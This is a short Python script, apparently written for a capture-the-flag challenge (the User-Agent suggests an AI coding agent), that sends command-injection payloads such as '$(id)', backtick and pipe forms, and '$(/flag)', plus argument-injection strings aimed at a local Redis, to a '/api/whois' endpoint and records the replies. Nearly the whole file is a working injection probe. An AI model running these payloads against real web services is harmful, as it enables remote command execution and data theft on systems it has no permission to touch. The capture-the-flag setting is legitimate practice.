#!/usr/bin/env python3
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

BASE = "http://13e9b7b5e25940d4984da5247fa09d900.chal2.teagod.tech:8003"
OUT = Path(__file__).resolve().parent / "exec_probe"
OUT.mkdir(exist_ok=True)

def post(domain, timeout=10):
    req = urllib.request.Request(
        BASE + "/api/whois",
        data=urllib.parse.urlencode({"domain": domain}).encode(),
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-exec-probe"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

payloads = [
    "$(id)",
    "$(id).com",
    "$(/flag)",
    "$(/flag).com",
    "`id`",
    "`/flag`",
    "example.com|id",
    "example.com|/flag",
    "example.com`id`",
    "example.com$(id)",
    "a.com -h 127.0.0.1 -p 6379 SET x y",
    "a.com -h 127.0.0.1 -p 6379 GET x",
]

lines = []
for p in payloads:
    st, out = post(p)
    lines.append(f"### {p}\nstatus={st}\n{out[:2000]}\n")
(OUT / "summary.txt").write_text("\n".join(lines), errors="replace")
print((OUT / "summary.txt").read_text())
